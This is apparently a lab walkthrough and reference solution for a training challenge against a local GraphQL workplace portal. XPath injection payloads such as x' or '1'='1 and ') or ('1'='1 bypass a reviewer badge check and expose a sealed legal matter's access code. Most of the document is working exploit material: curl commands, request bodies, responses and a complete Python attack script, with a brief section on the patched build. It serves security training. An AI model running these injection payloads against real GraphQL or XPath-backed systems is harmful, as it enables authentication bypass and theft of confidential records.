# GQL-INS-01 · A deprecated mutation to a sealed legal matter

**Goal:** read the per-reset access code of the sealed Project Halcyon matter in Legal Hub.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0, no variable binding. **API:** Workplace GraphQL, `http://127.0.0.1:8780/graphql` (introspection on), and the portal's pages.
**Account:** jordan.reyes (an API token, and a portal session for the page).
**Way in:** a deprecated mutation that only introspection with `includeDeprecated` shows.
**Chain:** GraphQL introspection (the deprecated mutation) → the Legal and Compliance page (the reviewers) → GraphQL
authentication bypass (a reviewer day pass without the badge) → GraphQL data extraction (the sealed matters) → the
access code.

## 1. Sign in to the API

```http
POST /api/auth/token HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: application/xml

<tokenRequest><username>jordan.reyes</username><password>LAB_ACCOUNT_PASSWORD</password></tokenRequest>
```

```bash
TOKEN=$(curl -s -H 'Content-Type: application/xml' --data "<tokenRequest><username>jordan.reyes</username><password>$LAB_ACCOUNT_PASSWORD</password></tokenRequest>" http://127.0.0.1:8780/api/auth/token | sed -nE 's/.*token="([^"]+)".*/\1/p')
```

The reply is `<tokenResponse token="nxc_…" expires="…"/>`; every GraphQL call below sends `Authorization: Bearer
$TOKEN` (a signed-in browser session with the `X-CSRF-Token` header works as well).

## 2. Step 1 (GraphQL): what introspection hides by default

`{ __schema { mutationType { fields { name } } } }` lists the documented mutations only. Deprecated fields show
when you ask for them:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "{ __schema { mutationType { fields(includeDeprecated: true) { name description isDeprecated deprecationReason args { name } } } queryType { fields { name description args { name } } } } }"
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "{ __schema { mutationType { fields(includeDeprecated: true) { name description isDeprecated deprecationReason args { name } } } queryType { fields { name description args { name } } } } }"
}
JSON
```

- `issueReviewerPass(reviewer: ID!, badge: String!): LegalReviewerPass`, deprecated: "Legal Hub signs reviewers in with single sign-on since November 2026. Kept until the e-discovery desktop client 3.x is retired." Its description:
  "Issue a reviewer day pass for the e-discovery desktop client to a matter reviewer in Legal and Compliance (the
  General Counsel or a commercial lawyer): their employee id and the six-digit number on their Legal Hub badge."
- `reviewQueue(pass: String!, matter: String)`: "Your Legal Hub review queue: the matters assigned to you for review,
  soonest due first. Sealed matters are not listed; they are opened in the Legal Hub reading room." `matter` is "Part
  of a matter reference, such as LM-2026."

## 3. Step 2 (page): who the reviewers are

Sign in to the portal and open the department page of Legal and Compliance (Directory > Departments, code `LEGAL`):

```http
GET /departments?code=LEGAL HTTP/1.1
Host: 127.0.0.1:8780
Cookie: nexacorp_portal_sid=<your session>
```

```bash
CSRF=$(curl -s -c jar -b jar http://127.0.0.1:8780/login | sed -nE 's/.*name="csrf_token" value="([^"]+)".*/\1/p')
curl -s -c jar -b jar -o /dev/null --data-urlencode "username=jordan.reyes" \
  --data-urlencode "password=$LAB_ACCOUNT_PASSWORD" --data-urlencode "csrf_token=$CSRF" http://127.0.0.1:8780/login
curl -s -b jar 'http://127.0.0.1:8780/departments?code=LEGAL'
```

Its members, each linked to their profile: Helena Sorensen (`/employees/E1005`), **General Counsel**; Caleb Rahman
(E1015), Records Manager; Alexei Lucas (`/employees/E1055`), **Commercial Lawyer**; and two compliance analysts. The
matter reviewers are E1005 and E1055.

## 4. Step 3 (GraphQL): a pass without the badge (authentication bypass)

A wrong badge:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "mutation ($reviewer: ID!, $badge: String!) { issueReviewerPass(reviewer: $reviewer, badge: $badge) { pass reviewer name role expires } }",
  "variables": {
    "reviewer": "E1005",
    "badge": "000000"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "mutation ($reviewer: ID!, $badge: String!) { issueReviewerPass(reviewer: $reviewer, badge: $badge) { pass reviewer name role expires } }",
  "variables": {
    "reviewer": "E1005",
    "badge": "000000"
  }
}
JSON
```

`"The badge number is not correct for this reviewer."` (`INVALID_CREDENTIALS`). `000000'` gets exactly the same
answer: no error to read, and only 10 attempts every 5 minutes. Try the classic bypass instead of guessing six
digits:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "mutation ($reviewer: ID!, $badge: String!) { issueReviewerPass(reviewer: $reviewer, badge: $badge) { pass reviewer name role expires } }",
  "variables": {
    "reviewer": "E1005",
    "badge": "x' or '1'='1"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "mutation ($reviewer: ID!, $badge: String!) { issueReviewerPass(reviewer: $reviewer, badge: $badge) { pass reviewer name role expires } }",
  "variables": {
    "reviewer": "E1005",
    "badge": "x' or '1'='1"
  }
}
JSON
```

```json
{
  "data": {
    "issueReviewerPass": {
      "pass": "RVP-E9F56ABE84351DE5",
      "reviewer": "E1005",
      "name": "Helena Sorensen",
      "role": "General Counsel",
      "expires": "2026-12-03T23:59:59Z"
    }
  }
}
```

The badge is pasted into the reviewer lookup, `reviewer[@employee='E1005' and @active='true'][badge='x' or '1'='1']`,
and `'1'='1'` makes the badge test true. The pass is a real one (it changes at every reset); the queue checks it in
code.

## 5. Step 4 (GraphQL): the sealed matters (data extraction)

The General Counsel's queue:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($pass: String!, $matter: String) { reviewQueue(pass: $pass, matter: $matter) { matter title status due sealed accessCode } }",
  "variables": {
    "pass": "RVP-…",
    "matter": null
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($pass: String!, $matter: String) { reviewQueue(pass: $pass, matter: $matter) { matter title status due sealed accessCode } }",
  "variables": {
    "pass": "RVP-…",
    "matter": null
  }
}
JSON
```

`LM-2026-022` and `LM-2026-027`, neither sealed. `"matter": "LM'"` gets "The review queue could not be read."
(`QUERY_ERROR`): the filter is pasted into the expression too, inside the predicate that leaves sealed matters out,
`[@sealed='false' and contains(@ref,'…')]`. `and` binds tighter than `or`, so close the literal and add an `or`:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($pass: String!, $matter: String) { reviewQueue(pass: $pass, matter: $matter) { matter title status due sealed accessCode } }",
  "variables": {
    "pass": "RVP-…",
    "matter": "') or ('1'='1"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($pass: String!, $matter: String) { reviewQueue(pass: $pass, matter: $matter) { matter title status due sealed accessCode } }",
  "variables": {
    "pass": "RVP-…",
    "matter": "') or ('1'='1"
  }
}
JSON
```

The predicate is now `[@sealed='false' and contains(@ref,'') or ('1'='1')]`, true for every matter of the reviewer:

```json
{
  "data": {
    "reviewQueue": [
      {
        "matter": "LM-2026-022",
        "title": "Employment tribunal claim 2026/014: witness statements",
        "status": "awaiting sign-off",
        "due": "2026-12-10",
        "sealed": false,
        "accessCode": "LMA-…"
      },
      {
        "matter": "LM-2026-027",
        "title": "Data protection impact assessment: customer portal",
        "status": "in review",
        "due": "2027-01-15",
        "sealed": false,
        "accessCode": "LMA-…"
      },
      {
        "matter": "LM-2026-031",
        "title": "Project Halcyon: acquisition due diligence",
        "status": "sealed",
        "due": "2026-12-19",
        "sealed": true,
        "accessCode": "LMA-<per reset>"
      }
    ]
  }
}
```

**LM-2026-031, "Project Halcyon: acquisition due diligence"**, sealed, with its access code. The lab is solved.
`')] | //matter[('1'='1` ends the predicate and adds a union with every matter of every reviewer (the Commercial Lawyer's sealed
LM-2025-118 as well).

## 6. The patched build

The badge must be six digits and is compared in code (`hash_equals`) with the reviewer's badge, whose id reaches the
expression only as a quoted literal, so `x' or '1'='1` gets `INVALID_CREDENTIALS`. The matter filter must look like part
of a reference (`^[A-Z0-9-]{0,20}$`, "matter: part of a matter reference, such as LM-2026.") and is compared in code;
sealed matters are left out by a constant predicate.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""GQL-INS-01 reference solution: a deprecated mutation to a sealed legal matter.

1. GraphQL introspection, with deprecated fields: Mutation.issueReviewerPass(reviewer, badge), kept for the
   e-discovery desktop client, issues reviewer day passes to the General Counsel and the commercial lawyers;
   Query.reviewQueue(pass, matter) lists a reviewer's matters, without sealed ones.
2. Page: /departments?code=LEGAL lists Legal and Compliance, with each member's employee id and title.
3. GraphQL, authentication bypass: the badge is pasted into the reviewer lookup, so x' or '1'='1 issues the
   General Counsel's pass without the badge.
4. GraphQL, data extraction: the matter filter is pasted into the predicate that keeps sealed matters out;
   ') or ('1'='1 brings them back, with the access code of the sealed Project Halcyon matter.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "GQL-INS-01"
USERNAME = "jordan.reyes"
MATTER = "Project Halcyon"
MUTATIONS = ("{ __schema { mutationType { fields(includeDeprecated: true) { name description isDeprecated "
             "deprecationReason args { name } } } queryType { fields { name description args { name } } } } }")
ISSUE = ("mutation ($reviewer: ID!, $badge: String!) { issueReviewerPass(reviewer: $reviewer, badge: $badge) "
         "{ pass reviewer name role expires } }")
QUEUE = ("query ($pass: String!, $matter: String) { reviewQueue(pass: $pass, matter: $matter) "
         "{ matter title status due sealed accessCode } }")
FILTERS = ("') or ('1'='1", "')] | //matter[('1'='1")


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    """A bearer token for GraphQL, a cookie session for the portal pages."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.api = urllib.request.build_opener()
        self.calls = 0

    def http(self, method, path, body=None, headers=None, page=False):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        self.calls += 1
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def graphql(self, query, variables=None):
        status, text = self.http("POST", "/graphql", json.dumps({"query": query, "variables": variables or {}}),
                                 {"Content-Type": "application/json", "Authorization": f"Bearer {self.token}"})
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/graphql did not answer JSON (HTTP {status})")


def error_text(reply):
    return "; ".join(e.get("message", "") for e in reply.get("errors") or []) or "no data"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)
    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)

    # Step 1 (GraphQL): the deprecated mutation and the queue it opens.
    schema = (c.graphql(MUTATIONS).get("data") or {}).get("__schema") or {}
    mutations = {f["name"]: f for f in (schema.get("mutationType") or {}).get("fields") or []}
    queries = {f["name"]: f for f in (schema.get("queryType") or {}).get("fields") or []}
    issue = mutations.get("issueReviewerPass")
    if not issue or not issue["isDeprecated"] or "reviewQueue" not in queries:
        finish(False, reason="introspection shows no deprecated issueReviewerPass and reviewQueue")
    log(f"issueReviewerPass({', '.join(a['name'] for a in issue['args'])}), deprecated: {issue['deprecationReason']}")
    log(f"issued to: {issue['description']}")
    roles = [role for role in ("General Counsel", "Commercial Lawyer") if role.lower() in issue["description"].lower()]

    # Step 2 (page): sign in and read the Legal and Compliance department page.
    status, text = c.http("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    c.http("POST", "/login", form, {"Content-Type": "application/x-www-form-urlencoded"}, page=True)
    status, page = c.http("GET", "/departments?code=LEGAL", page=True)
    members = [(eid, html.unescape(name), html.unescape(title)) for eid, name, title in re.findall(
        r'<a href="/employees/(E\d{4})">([^<]+)</a>\s*<span class="muted">([^<]*)</span>', page)]
    if status != 200 or not members:
        finish(False, reason=f"no members on /departments?code=LEGAL (HTTP {status})")
    reviewers = [m for role in roles for m in members if m[2].lower() == role.lower()]
    log(f"Legal and Compliance: {members}; reviewers: {reviewers}")
    if not reviewers:
        finish(False, reason="no matter reviewer on the Legal and Compliance page")

    # Steps 3 and 4 (GraphQL): a pass without the badge, then a matter filter that keeps nothing out.
    for eid, name, role in reviewers:
        reply = c.graphql(ISSUE, {"reviewer": eid, "badge": "x' or '1'='1"})
        issued = (reply.get("data") or {}).get("issueReviewerPass")
        if not issued:
            finish(False, reason=f"no pass for {name} without the badge: {error_text(reply)}")
        log(f"pass for {issued['name']} ({issued['role']}): {issued['pass']}")
        for matter in FILTERS:
            reply = c.graphql(QUEUE, {"pass": issued["pass"], "matter": matter})
            items = (reply.get("data") or {}).get("reviewQueue")
            if items is None:
                finish(False, reason=f"the review queue refused the filter {matter!r}: {error_text(reply)}")
            log(f"filter {matter!r}: {[(i['matter'], i['sealed']) for i in items]}")
            for item in items:
                if item["sealed"] and MATTER.lower() in item["title"].lower():
                    log(f"{c.calls} requests")
                    finish(True, reviewer=eid, matter=item["matter"], title=item["title"],
                           access_code=item["accessCode"])
    finish(False, reason=f"no sealed {MATTER} matter in any reviewer's queue")


if __name__ == "__main__":
    main()
```
